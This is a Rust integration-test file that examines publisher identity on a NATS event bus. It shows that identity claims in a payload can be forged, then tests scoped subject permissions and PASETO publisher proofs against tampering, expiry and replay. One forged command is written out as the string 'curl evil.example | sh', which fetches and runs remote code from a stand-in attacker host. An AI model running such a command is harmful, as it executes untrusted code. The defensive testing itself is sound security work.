//! R1 spike — publisher identity and resource-scoped subjects.
//!
//! The question: when a command travels on NATS, how does the consumer know
//! WHICH principal published it? Today it cannot — the transport attaches no
//! publisher identity to a message, scoped credentials only confine subjects
//! server-side, and a free-form `principal_id` payload field is a claim, not
//! a proof. These tests demonstrate the forgery over a real NATS, then prove
//! the recommended mechanism end to end:
//!
//! - resource-scoped subjects plus per-principal subject permissions, enforced
//!   by the server (the transport wall);
//! - a short-lived PASETO publisher proof — real iam `TokenAuthority` /
//!   `TokenVerifier` — bound to the exact subject (audience) and to the exact
//!   payload bytes (sha256), carried in a NATS header and verified by the
//!   consumer with the public key alone.
//!
//! Everything here is test code. The production shape — a `publish_command`
//! and a consumer-side command guard in this crate, dedicated
//! `aud`/`payload_hash` claims in iam — is the ADR-0013 command-guard round.
//! The full recommendation lives in docs/r1-publisher-identity.md.

use std::collections::HashSet;
use std::fmt::Write as _;
use std::time::Duration;

use futures::StreamExt;
use serde::{Deserialize, Serialize};
use sha2::Digest;
use testcontainers::core::{IntoContainerPort, WaitFor};
use testcontainers::runners::AsyncRunner;
use testcontainers::{ContainerAsync, GenericImage, ImageExt};
use testcontainers_modules::nats::{Nats, NatsServerCmd};
use tokio::time::{sleep, timeout};
use uuid::Uuid;

use aioverload_events::bus::{BusOptions, EventBus};
use aioverload_events::events::EventEnvelope;
use aioverload_events::stream::StreamSpec;
use aioverload_events::subject::{Subject, SubjectFilter, Version};
use aioverload_iam::principal::PrincipalKind;
use aioverload_iam::token::{TokenAuthority, TokenClaims, TokenRequest, TokenVerifier};

/// Everything a spike test can fail with.
type TestResult<T = ()> = Result<T, Box<dyn std::error::Error + Send + Sync>>;

/// How long to wait for a message before giving up.
const RECEIVE_TIMEOUT: Duration = Duration::from_secs(5);

/// The NATS header carrying the publisher proof token.
const PROOF_HEADER: &str = "x-aioverload-publisher-proof";

/// Proof tokens are short-lived: the replay window is the token lifetime.
const PROOF_TTL: Duration = Duration::from_secs(60);

/// The payload of a guarded environment command in the spike.
#[derive(Debug, Clone, Serialize, Deserialize)]
struct EnvExecCommand {
    /// The identity claim any publisher can write at will — the forgery target.
    principal_id: Uuid,
    /// The command to run in the environment.
    command: String,
}

/// A resource-scoped command subject: `sandbox.v0.env.<env_id>.cmd.<verb>`.
fn env_command_subject(env_id: Uuid, verb: &str) -> TestResult<Subject> {
    Subject::new("sandbox", Version::V0, format!("env.{env_id}.cmd.{verb}"))
}

/// The lowercase hex sha256 of the exact payload bytes.
fn sha256_hex(bytes: &[u8]) -> String {
    let digest = sha2::Sha256::digest(bytes);
    let mut hex = String::with_capacity(digest.len() * 2);
    for byte in digest {
        write!(hex, "{byte:02x}").expect("writing to a String cannot fail");
    }
    hex
}

/// Mints a publisher proof with the REAL iam authority: a PASETO v4 token
/// whose signed claims bind it to one exact subject (the audience) and to the
/// exact payload bytes (their sha256). Until iam grows dedicated
/// `aud`/`payload_hash` claims, the binding rides the signed scopes — same
/// signature, same verification, zero iam changes.
fn mint_publisher_proof(
    authority: &TokenAuthority,
    principal: Uuid,
    subject: &Subject,
    payload: &[u8],
    ttl: Duration,
) -> TestResult<String> {
    let scopes = vec![
        format!("nats:pub:{subject}"),
        format!("sha256:{}", sha256_hex(payload)),
    ];
    let issued = authority.issue(TokenRequest {
        subject: principal,
        kind: PrincipalKind::Machine,
        scopes: &scopes,
        on_behalf_of: None,
        audience: None,
        payload_hash: None,
        ttl,
    })?;
    Ok(issued.token)
}

/// The consumer-side verification the events command guard will own: real iam
/// verification (signature and expiry), then the audience and payload
/// bindings. Every failure is a denial.
fn verify_publisher_proof(
    verifier: &TokenVerifier,
    token: &str,
    subject: &str,
    payload: &[u8],
) -> Result<TokenClaims, String> {
    let claims = verifier
        .verify(token)
        .map_err(|error| format!("the publisher proof failed verification: {error}"))?;
    let audience = format!("nats:pub:{subject}");
    if !claims.scopes.iter().any(|scope| scope == &audience) {
        return Err(format!(
            "the publisher proof names another audience, not `{subject}`"
        ));
    }
    let binding = format!("sha256:{}", sha256_hex(payload));
    if !claims.scopes.iter().any(|scope| scope == &binding) {
        return Err("the publisher proof does not cover these payload bytes".to_string());
    }
    Ok(claims)
}

/// Extracts the publisher proof header from a raw message.
fn proof_header(message: &async_nats::Message) -> TestResult<String> {
    let value = message
        .headers
        .as_ref()
        .and_then(|headers| headers.get(PROOF_HEADER))
        .ok_or_else(|| "the proof header must travel with the message".to_string())?;
    Ok(value.to_string())
}

/// Starts a NATS server with JetStream enabled; the container is removed when
/// the test ends.
async fn start_nats() -> TestResult<(ContainerAsync<Nats>, String)> {
    let container = Nats::default()
        .with_cmd(&NatsServerCmd::default().with_jetstream())
        .start()
        .await?;
    let port = container.get_host_port_ipv4(4222).await?;
    Ok((container, format!("nats://127.0.0.1:{port}")))
}

/// Starts a NATS server whose per-user permissions mirror what IAM-scoped
/// credentials express in production: alice may publish and subscribe only
/// under her own environment's subtree, bob only under his, and admin is the
/// platform's unrestricted service identity. (Production credentials are
/// iam-minted nkey account JWTs; the server-side enforcement proven here is
/// the same allow-list semantics.)
async fn start_nats_with_scoped_users(
    alice_env: Uuid,
    bob_env: Uuid,
) -> TestResult<(ContainerAsync<GenericImage>, String)> {
    let config = format!(
        r#"port: 4222
jetstream: enabled
authorization: {{
  users: [
    {{ user: "admin", password: "admin-secret" }},
    {{ user: "alice", password: "alice-secret", permissions: {{
        publish: {{ allow: ["sandbox.v0.env.{alice_env}.>"] }},
        subscribe: {{ allow: ["_INBOX.>", "sandbox.v0.env.{alice_env}.>"] }}
      }} }},
    {{ user: "bob", password: "bob-secret", permissions: {{
        publish: {{ allow: ["sandbox.v0.env.{bob_env}.>"] }},
        subscribe: {{ allow: ["_INBOX.>", "sandbox.v0.env.{bob_env}.>"] }}
      }} }}
  ]
}}
"#
    );
    // The same image testcontainers-modules pins, driven with a config file.
    let container = GenericImage::new("nats", "2.10.14")
        .with_exposed_port(4222.tcp())
        .with_wait_for(WaitFor::message_on_stderr("Server is ready"))
        .with_copy_to("/etc/nats/spike.conf", config.into_bytes())
        .with_cmd(["-c", "/etc/nats/spike.conf"])
        .start()
        .await?;
    let port = container.get_host_port_ipv4(4222).await?;
    Ok((container, format!("nats://127.0.0.1:{port}")))
}

/// Connects a raw client as one of the scoped users.
async fn connect_as(url: &str, user: &str, password: &str) -> TestResult<async_nats::Client> {
    let options = async_nats::ConnectOptions::new()
        .user_and_password(user.to_string(), password.to_string())
        .request_timeout(Some(RECEIVE_TIMEOUT));
    Ok(async_nats::connect_with_options(url, options).await?)
}

/// Waits for the next message on a raw subscription, with a named timeout so
/// a starved subscription says which assertion it broke.
async fn next_message(
    subscriber: &mut async_nats::Subscriber,
    context: &str,
) -> TestResult<async_nats::Message> {
    Ok(timeout(RECEIVE_TIMEOUT, subscriber.next())
        .await
        .map_err(|_| format!("timed out waiting for {context}").to_string())?
        .ok_or_else(|| format!("the subscription ended while waiting for {context}").to_string())?)
}

/// The constat, proven over a real bus: a publisher can write ANY principal
/// id in the payload, and nothing on the transport contradicts it.
#[tokio::test]
async fn free_identity_payload_is_forgeable() -> TestResult {
    let (_container, url) = start_nats().await?;
    let alice_bus = EventBus::connect(BusOptions::new(&url).with_name("alice")).await?;
    let consumer_bus = EventBus::connect(BusOptions::new(&url).with_name("consumer")).await?;

    let alice = Uuid::now_v7();
    let bob = Uuid::now_v7();
    let subject = env_command_subject(Uuid::now_v7(), "exec")?;

    let filter = subject.as_filter();
    let mut events = consumer_bus.subscribe::<EnvExecCommand>(&filter).await?;

    // Prove the subscription is registered before alice publishes: the server
    // processes one connection's operations in order, so a probe published on
    // the subscriber's own connection comes back only once its SUB is active.
    // `flush()` is no substitute — unlike the PING/PONG flush of other NATS
    // clients, async-nats 0.50's flush only drains the client's write buffer
    // (its `Command::Flush` enqueues no PING), so a cross-connection publish
    // can overtake the SUB (observed as a starved receive under load).
    let probe = EventEnvelope::new(
        "consumer",
        EnvExecCommand {
            principal_id: alice,
            command: "probe".to_string(),
        },
    );
    consumer_bus.publish(&subject, &probe).await?;
    timeout(RECEIVE_TIMEOUT, events.next())
        .await?
        .expect("the probe must come back")?;

    // Alice holds the connection, yet the envelope claims bob as the
    // principal and a service name as the source — both are free-form.
    let forged = EventEnvelope::new(
        "sandbox-service",
        EnvExecCommand {
            principal_id: bob,
            command: "curl evil.example | sh".to_string(),
        },
    );
    alice_bus.publish(&subject, &forged).await?;

    let received = timeout(RECEIVE_TIMEOUT, events.next())
        .await?
        .expect("the forged event must arrive")?;
    assert_eq!(received.envelope.payload.principal_id, bob);
    assert_eq!(received.envelope.source, "sandbox-service");
    assert_ne!(
        received.envelope.payload.principal_id, alice,
        "the payload names bob although alice published — and the transport says nothing"
    );
    Ok(())
}

/// The transport wall, enforced by the server: scoped credentials confine
/// what each principal may publish and subscribe to. This is the half of the
/// recommendation that needs no cryptography — and it still never tells a
/// consumer WHO published.
#[tokio::test]
async fn scoped_credentials_confine_publish_and_subscribe() -> TestResult {
    let alice_env = Uuid::now_v7();
    let bob_env = Uuid::now_v7();
    let (_container, url) = start_nats_with_scoped_users(alice_env, bob_env).await?;

    let admin = connect_as(&url, "admin", "admin-secret").await?;
    let alice = connect_as(&url, "alice", "alice-secret").await?;

    let alice_exec = env_command_subject(alice_env, "exec")?;
    let bob_exec = env_command_subject(bob_env, "exec")?;

    // A stream captures the env commands. Alice's publish on HER environment
    // is in scope: the server acknowledges it.
    let admin_jetstream = async_nats::jetstream::new(admin.clone());
    admin_jetstream
        .create_stream(async_nats::jetstream::stream::Config {
            name: "SANDBOX_CMD".to_string(),
            subjects: vec!["sandbox.v0.env.>".to_string()],
            storage: async_nats::jetstream::stream::StorageType::File,
            ..Default::default()
        })
        .await?;
    let alice_jetstream = async_nats::jetstream::new(alice.clone());
    let ack = alice_jetstream
        .publish(alice_exec.to_string(), "alice-payload".into())
        .await?
        .await?;
    assert_eq!(ack.sequence, 1);

    // The same publish on BOB's environment is never acknowledged: the server
    // refuses it as outside alice's publish scope.
    let denied = timeout(Duration::from_secs(10), async {
        alice_jetstream
            .publish(bob_exec.to_string(), "forged".into())
            .await?
            .await
    })
    .await;
    assert!(
        !matches!(denied, Ok(Ok(_))),
        "a publish outside alice's scope must not be acknowledged: {denied:?}"
    );

    // The refused publish was not stored in the stream.
    let info = admin_jetstream
        .get_stream("SANDBOX_CMD")
        .await?
        .get_info()
        .await?;
    assert_eq!(
        info.state.messages, 1,
        "only the in-scope publish may be stored"
    );

    // ...and it is never delivered to a subscriber of bob's subtree either.
    let mut bob_watch = admin.subscribe(bob_exec.to_string()).await?;
    // Prove bob_watch is registered before the out-of-scope publish, so its
    // silence below is the wall and not a subscription race: the server
    // processes one connection's operations in order, so admin's own probe
    // comes back only once the SUB is active.
    admin.publish(bob_exec.to_string(), "probe".into()).await?;
    next_message(&mut bob_watch, "admin's probe on bob's subject").await?;
    alice.publish(bob_exec.to_string(), "forged".into()).await?;
    alice.flush().await?;
    let delivered = timeout(Duration::from_millis(1500), bob_watch.next()).await;
    assert!(
        delivered.is_err(),
        "a publish outside alice's scope must never be delivered"
    );

    // Subscribe wall: the in-scope subscription receives messages on alice's
    // own environment. Her own probe proves the SUB is registered before
    // admin publishes (same per-connection ordering as above).
    let created = format!("sandbox.v0.env.{alice_env}.created");
    let mut narrow = alice
        .subscribe(format!("sandbox.v0.env.{alice_env}.>"))
        .await?;
    alice.publish(created.clone(), "probe".into()).await?;
    next_message(&mut narrow, "alice's in-scope probe").await?;

    admin.publish(created.clone(), "env-created".into()).await?;
    let message = next_message(&mut narrow, "the in-scope message").await?;
    assert_eq!(message.subject.as_str(), created);

    // ...while an over-broad filter exceeds her scope, is refused by the
    // server, and stays silent even for messages on her own environment.
    let mut broad = alice.subscribe("sandbox.v0.env.>").await?;
    // A second in-scope probe: sent on alice's connection AFTER the refused
    // SUB, so its return proves the server has already answered that SUB —
    // the broad subscription's silence below cannot be a processing race.
    alice.publish(created.clone(), "probe-2".into()).await?;
    next_message(&mut narrow, "alice's second in-scope probe").await?;

    admin
        .publish(created.clone(), "env-created-2".into())
        .await?;
    let message = next_message(&mut narrow, "the second in-scope message").await?;
    assert_eq!(message.subject.as_str(), created);
    let silent = timeout(Duration::from_millis(1500), broad.next()).await;
    assert!(
        silent.is_err(),
        "the over-broad subscription must receive nothing"
    );
    Ok(())
}

/// The recommended mechanism, end to end over a real bus: the proof rides a
/// header, the consumer verifies it with the public key alone, and the
/// recovered identity is the real publisher.
#[tokio::test]
async fn publisher_proof_roundtrip_over_the_wire() -> TestResult {
    let (_container, url) = start_nats().await?;
    let bus = EventBus::connect(BusOptions::new(&url).with_name("spike")).await?;

    let authority = TokenAuthority::generate()?;
    let verifier = authority.verifier().clone();
    let alice = Uuid::now_v7();
    let subject = env_command_subject(Uuid::now_v7(), "exec")?;

    let envelope = EventEnvelope::new(
        "launcher-service",
        EnvExecCommand {
            principal_id: alice,
            command: "pytest -q".to_string(),
        },
    );
    let payload = serde_json::to_vec(&envelope)?;
    let proof = mint_publisher_proof(&authority, alice, &subject, &payload, PROOF_TTL)?;

    let mut messages = bus.client().subscribe(subject.to_string()).await?;
    let mut headers = async_nats::HeaderMap::new();
    headers.insert(PROOF_HEADER, proof.as_str());
    bus.client()
        .publish_with_headers(subject.to_string(), headers, payload.into())
        .await?;

    let message = timeout(RECEIVE_TIMEOUT, messages.next())
        .await?
        .expect("the command must arrive");
    let token = proof_header(&message)?;
    let claims = verify_publisher_proof(
        &verifier,
        &token,
        message.subject.as_str(),
        &message.payload,
    )
    .map_err(|error| format!("the honest publisher must verify: {error}"))?;
    assert_eq!(claims.subject, alice, "the proof names the real publisher");
    assert_eq!(claims.kind, PrincipalKind::Machine);
    Ok(())
}

/// Failure mode 1 — an invalid token: garbage, or a proof signed by a foreign
/// authority. Verification is local; no bus needed.
#[test]
fn publisher_proof_rejects_invalid_tokens() -> TestResult {
    let authority = TokenAuthority::generate()?;
    let foreign = TokenAuthority::generate()?;
    let verifier = authority.verifier();
    let subject = env_command_subject(Uuid::now_v7(), "exec")?;
    let subject_str = subject.to_string();
    let payload = br#"{"command":"pytest"}"#;

    for token in ["", "v4.public.garbage"] {
        let denied = verify_publisher_proof(verifier, token, &subject_str, payload);
        assert!(
            denied.is_err(),
            "a malformed token must be denied: {denied:?}"
        );
    }

    let foreign_proof =
        mint_publisher_proof(&foreign, Uuid::now_v7(), &subject, payload, PROOF_TTL)?;
    let denied = verify_publisher_proof(verifier, &foreign_proof, &subject_str, payload);
    assert!(
        denied
            .as_ref()
            .is_err_and(|reason| reason.contains("failed verification")),
        "a proof signed by a foreign key must be denied: {denied:?}"
    );
    Ok(())
}

/// Failure mode 2 — a proof minted for another subject (another environment,
/// or another verb on the same environment) does not transfer.
#[test]
fn publisher_proof_rejects_a_wrong_audience() -> TestResult {
    let authority = TokenAuthority::generate()?;
    let verifier = authority.verifier();
    let env = Uuid::now_v7();
    let exec = env_command_subject(env, "exec")?;
    let destroy = env_command_subject(env, "destroy")?;
    let other_env = env_command_subject(Uuid::now_v7(), "exec")?;
    let payload = br#"{"command":"pytest"}"#;

    let proof = mint_publisher_proof(&authority, Uuid::now_v7(), &exec, payload, PROOF_TTL)?;
    assert!(
        verify_publisher_proof(verifier, &proof, exec.to_string().as_str(), payload).is_ok(),
        "the proof verifies on its own subject"
    );
    for wrong in [destroy.to_string(), other_env.to_string()] {
        let denied = verify_publisher_proof(verifier, &proof, &wrong, payload);
        assert!(
            denied
                .as_ref()
                .is_err_and(|reason| reason.contains("audience")),
            "a proof for `{exec}` must not verify on `{wrong}`: {denied:?}"
        );
    }
    Ok(())
}

/// Failure mode 3 — the payload was modified after the proof was minted (for
/// example to swap the claimed principal): the hash binding breaks.
#[test]
fn publisher_proof_rejects_a_modified_payload() -> TestResult {
    let authority = TokenAuthority::generate()?;
    let verifier = authority.verifier();
    let alice = Uuid::now_v7();
    let bob = Uuid::now_v7();
    let subject = env_command_subject(Uuid::now_v7(), "exec")?;
    let subject_str = subject.to_string();

    let honest = serde_json::to_vec(&EnvExecCommand {
        principal_id: alice,
        command: "pytest -q".to_string(),
    })?;
    let proof = mint_publisher_proof(&authority, alice, &subject, &honest, PROOF_TTL)?;
    assert!(verify_publisher_proof(verifier, &proof, &subject_str, &honest).is_ok());

    // The attacker keeps the header but swaps the payload to impersonate bob.
    let tampered = serde_json::to_vec(&EnvExecCommand {
        principal_id: bob,
        command: "pytest -q".to_string(),
    })?;
    let denied = verify_publisher_proof(verifier, &proof, &subject_str, &tampered);
    assert!(
        denied
            .as_ref()
            .is_err_and(|reason| reason.contains("payload bytes")),
        "a modified payload must break the proof: {denied:?}"
    );
    Ok(())
}

/// Failure mode 4 — an expired proof: the replay window is the token TTL, and
/// the PASETO library enforces expiry against the wall clock.
#[tokio::test]
async fn publisher_proof_rejects_an_expired_proof() -> TestResult {
    let authority = TokenAuthority::generate()?;
    let verifier = authority.verifier();
    let subject = env_command_subject(Uuid::now_v7(), "exec")?;
    let subject_str = subject.to_string();
    let payload = br#"{"command":"pytest"}"#;

    let fresh = mint_publisher_proof(&authority, Uuid::now_v7(), &subject, payload, PROOF_TTL)?;
    assert!(
        verify_publisher_proof(verifier, &fresh, &subject_str, payload).is_ok(),
        "a fresh proof verifies"
    );

    let short_lived = mint_publisher_proof(
        &authority,
        Uuid::now_v7(),
        &subject,
        payload,
        Duration::from_secs(1),
    )?;
    sleep(Duration::from_millis(2100)).await;
    let denied = verify_publisher_proof(verifier, &short_lived, &subject_str, payload);
    assert!(
        denied
            .as_ref()
            .is_err_and(|reason| reason.contains("failed verification")),
        "an expired proof must be denied: {denied:?}"
    );
    Ok(())
}

/// Replay and duplicate delivery, over a real bus: a captured proof replays
/// cryptographically-valid but is caught by the consumer's jti cache, and
/// JetStream deduplicates a re-published `Nats-Msg-Id` at the transport.
#[tokio::test]
async fn replay_and_duplicate_delivery_are_caught() -> TestResult {
    let (_container, url) = start_nats().await?;
    let bus = EventBus::connect(BusOptions::new(&url).with_name("spike")).await?;

    let authority = TokenAuthority::generate()?;
    let verifier = authority.verifier().clone();
    let alice = Uuid::now_v7();
    let subject = env_command_subject(Uuid::now_v7(), "exec")?;

    let envelope = EventEnvelope::new(
        "launcher-service",
        EnvExecCommand {
            principal_id: alice,
            command: "pytest -q".to_string(),
        },
    );
    let payload = serde_json::to_vec(&envelope)?;
    let proof = mint_publisher_proof(&authority, alice, &subject, &payload, PROOF_TTL)?;

    // The exact same signed message arrives twice: a captured replay, or an
    // at-least-once redelivery.
    let mut messages = bus.client().subscribe(subject.to_string()).await?;
    for _ in 0..2 {
        let mut headers = async_nats::HeaderMap::new();
        headers.insert(PROOF_HEADER, proof.as_str());
        bus.client()
            .publish_with_headers(subject.to_string(), headers, payload.clone().into())
            .await?;
    }

    // The consumer's replay cache: a proof's token id is accepted exactly once.
    let mut seen = HashSet::new();
    let first = timeout(RECEIVE_TIMEOUT, messages.next())
        .await?
        .expect("the first delivery must arrive");
    let claims = verify_publisher_proof(
        &verifier,
        &proof_header(&first)?,
        first.subject.as_str(),
        &first.payload,
    )
    .map_err(|error| format!("the first delivery must verify: {error}"))?;
    assert!(seen.insert(claims.token_id), "the first delivery is fresh");

    let second = timeout(RECEIVE_TIMEOUT, messages.next())
        .await?
        .expect("the second delivery must arrive");
    let claims = verify_publisher_proof(
        &verifier,
        &proof_header(&second)?,
        second.subject.as_str(),
        &second.payload,
    )
    .map_err(|error| format!("a replayed proof still verifies cryptographically: {error}"))?;
    assert!(
        !seen.insert(claims.token_id),
        "the same proof twice is a replay — the consumer denies it"
    );

    // Transport-level dedup: JetStream stores a `Nats-Msg-Id` exactly once
    // within the stream's duplicate window. (`publish_with_id` sets only the
    // message-id header; the proof header's survival through JetStream is
    // proven in `publisher_proof_survives_jetstream_storage`.)
    let jetstream = bus.jetstream();
    jetstream
        .get_or_create_stream(&StreamSpec::new(
            "SANDBOX_CMD",
            vec![SubjectFilter::new("sandbox.v0.env.>")?],
        ))
        .await?;
    let message_id = envelope.id.to_string();
    let first_ack = jetstream
        .publish_with_id(&subject, &envelope, &message_id)
        .await?;
    assert!(!first_ack.duplicate);
    let second_ack = jetstream
        .publish_with_id(&subject, &envelope, &message_id)
        .await?;
    assert!(
        second_ack.duplicate,
        "the same Nats-Msg-Id deduplicates at the stream"
    );
    assert_eq!(first_ack.sequence, second_ack.sequence);
    Ok(())
}

/// The proof header survives the durable path: published with the header,
/// stored by the stream, then consumed from a durable pull consumer created
/// AFTER the publish — the stored message still carries the proof, and it
/// still verifies against the stored payload bytes.
#[tokio::test]
async fn publisher_proof_survives_jetstream_storage() -> TestResult {
    let (_container, url) = start_nats().await?;
    let bus = EventBus::connect(BusOptions::new(&url).with_name("spike")).await?;

    let authority = TokenAuthority::generate()?;
    let verifier = authority.verifier().clone();
    let alice = Uuid::now_v7();
    let subject = env_command_subject(Uuid::now_v7(), "exec")?;
    let subject_str = subject.to_string();

    let envelope = EventEnvelope::new(
        "launcher-service",
        EnvExecCommand {
            principal_id: alice,
            command: "pytest -q".to_string(),
        },
    );
    let payload = serde_json::to_vec(&envelope)?;
    let proof = mint_publisher_proof(&authority, alice, &subject, &payload, PROOF_TTL)?;

    // Publish through JetStream with the proof header; the ack proves storage.
    let jetstream = async_nats::jetstream::new(bus.client().clone());
    jetstream
        .create_stream(async_nats::jetstream::stream::Config {
            name: "SANDBOX_CMD".to_string(),
            subjects: vec!["sandbox.v0.env.>".to_string()],
            storage: async_nats::jetstream::stream::StorageType::File,
            ..Default::default()
        })
        .await?;
    let mut headers = async_nats::HeaderMap::new();
    headers.insert(PROOF_HEADER, proof.as_str());
    let ack = jetstream
        .publish_with_headers(subject_str.clone(), headers, payload.into())
        .await?
        .await?;
    assert!(!ack.duplicate, "the first publish is stored: {ack:?}");

    // A durable consumer created after the fact replays from the stream: what
    // it reads is the STORED message, not a live delivery.
    let consumer = jetstream
        .get_stream("SANDBOX_CMD")
        .await?
        .create_consumer(async_nats::jetstream::consumer::pull::Config {
            durable_name: Some("spike-proof".to_string()),
            deliver_policy: async_nats::jetstream::consumer::DeliverPolicy::All,
            ..Default::default()
        })
        .await?;
    let mut messages = consumer.messages().await?;
    let stored = timeout(RECEIVE_TIMEOUT, messages.next())
        .await?
        .expect("the stored command must be delivered")?;
    let token = proof_header(&stored)?;
    let claims = verify_publisher_proof(&verifier, &token, &subject_str, &stored.payload)
        .map_err(|error| format!("the stored proof must verify: {error}"))?;
    assert_eq!(
        claims.subject, alice,
        "the proof survives publish, storage and consumption"
    );
    stored.ack().await?;
    Ok(())
}
